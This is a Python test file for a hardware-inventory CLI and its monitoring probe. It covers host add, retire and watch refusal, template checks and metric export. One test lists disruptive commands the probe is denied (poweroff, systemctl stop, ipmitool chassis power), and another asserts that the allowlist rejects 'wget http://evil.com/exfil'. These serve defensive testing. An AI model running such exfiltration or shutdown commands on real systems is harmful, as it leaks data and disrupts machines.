"""hw command tests — all paths resolved relative to __file__."""
import tempfile, subprocess, sys, json, os
from pathlib import Path

# ci/estate-feed/hw/tests/x.py -> parents: [0]=tests [1]=hw [2]=estate-feed [3]=ci [4]=repo
FEED_ROOT = Path(__file__).resolve().parents[2]   # ci/estate-feed
REPO = Path(__file__).resolve().parents[4]        # repo root
PROBE_SH = FEED_ROOT / "hwpulse" / "probe_linux.sh"
TEMPLATE = FEED_ROOT / "templates" / "inventory-hardware.yaml.example"
FEEDCTL = FEED_ROOT / "feedd" / "feedctl"

def _run_hw(*args):
    return subprocess.run(
        [sys.executable, "-m", "hw.hw", *args],
        capture_output=True, text=True,
        cwd=str(FEED_ROOT),
        env=dict(os.environ, PYTHONPATH=str(FEED_ROOT)),
    )

def test_hw_list_and_add():
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        r = _run_hw("--inventory-root", str(td), "list")
        assert r.returncode == 0, r.stderr
        r = _run_hw("--inventory-root", str(td), "add", "e03", "--environment", "core", "--address", "e03")
        assert r.returncode == 0, r.stderr
        r = _run_hw("--inventory-root", str(td), "list")
        assert "e03" in r.stdout

def test_hw_retire():
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        _run_hw("--inventory-root", str(td), "add", "e03", "--environment", "core")
        r = _run_hw("--inventory-root", str(td), "retire", "e03", "--words", "retire e03", "--where", "c:1")
        assert r.returncode == 0, r.stderr

def test_hw_watch_retired_refused():
    """F9: watch must refuse retired host."""
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        _run_hw("--inventory-root", str(td), "add", "e03", "--environment", "core")
        _run_hw("--inventory-root", str(td), "retire", "e03", "--words", "retire e03", "--where", "c:1")
        r = _run_hw("--inventory-root", str(td), "watch", "e03", "--words", "watch e03", "--where", "c:2")
        assert r.returncode != 0, "retired host must not be watchable"
        assert "retired" in (r.stderr + r.stdout).lower()

def test_hw_template_all_false():
    sys.path.insert(0, str(FEED_ROOT))
    from hw import miniyaml
    data = miniyaml.loads(TEMPLATE.read_text())
    assert data.get("machines"), "template must define machines"
    assert all(not m.get("watched") for m in data["machines"]), "template must be all watched:false"
    ids = {m["id"] for m in data["machines"]}
    assert "gpu413" not in ids and "gpu414" not in ids and "gpu415" not in ids

def test_hw_probe_no_state_changing():
    src = PROBE_SH.read_text()
    for bad in ["docker ", "kubectl ", "systemctl restart", "systemctl stop", "systemctl kill",
                "systemctl mask", "systemctl enable", "systemctl isolate", "systemctl daemon-reload",
                "nvidia-smi -r", "poweroff", "halt", "ipmitool chassis power"]:
        assert bad not in src, f"probe must not contain: {bad}"

def test_hw_probe_allowlist_enforced():
    """F7: probe_is_allowed must enforce allowlist, not only denylist."""
    sys.path.insert(0, str(FEED_ROOT))
    from hwpulse.probe import probe_is_allowed
    ok, _ = probe_is_allowed(PROBE_SH.read_text())
    assert ok, f"real probe must pass allowlist: {_}"
    # unknown command not in allowlist must fail (curl is allowed only for localhost health in the real probe)
    ok2, why = probe_is_allowed("wget http://evil.com/exfil")
    assert not ok2, f"wget must not be allowed (got ok={ok2}, why={why})"

def test_hw_prom_export():
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        sys.path.insert(0, str(FEED_ROOT))
        from hwpulse.export import export_prom
        hosts = [{"host":"e01","board":"default","state":"up","metrics":{"gpu_util":10,"gpu_temp":40,"disk_used_pct":30,"pool_healthy":True,"service_up":True},"age_seconds":5}]
        p = export_prom(td, hosts, {"gargantua01": 120})
        text = p.read_text()
        assert "estate_host_state" in text
        assert "estate_accel_util_percent" in text
        assert "estate_lane_age_seconds" in text

def test_hw_feedctl_hardware():
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        p = td/"estate"/"hardware.json"
        p.parent.mkdir(parents=True)
        p.write_text(json.dumps({"generated_at":"2026-12-04T00:00:00+00:00","hosts":[{"host":"e01","state":"up","board":"default"}],"lane_age_seconds":{}}))
        r = subprocess.run([sys.executable, str(FEEDCTL), "--feed-root", str(td), "hardware"], capture_output=True, text=True)
        assert r.returncode == 0 and "e01" in r.stdout, r.stderr + r.stdout
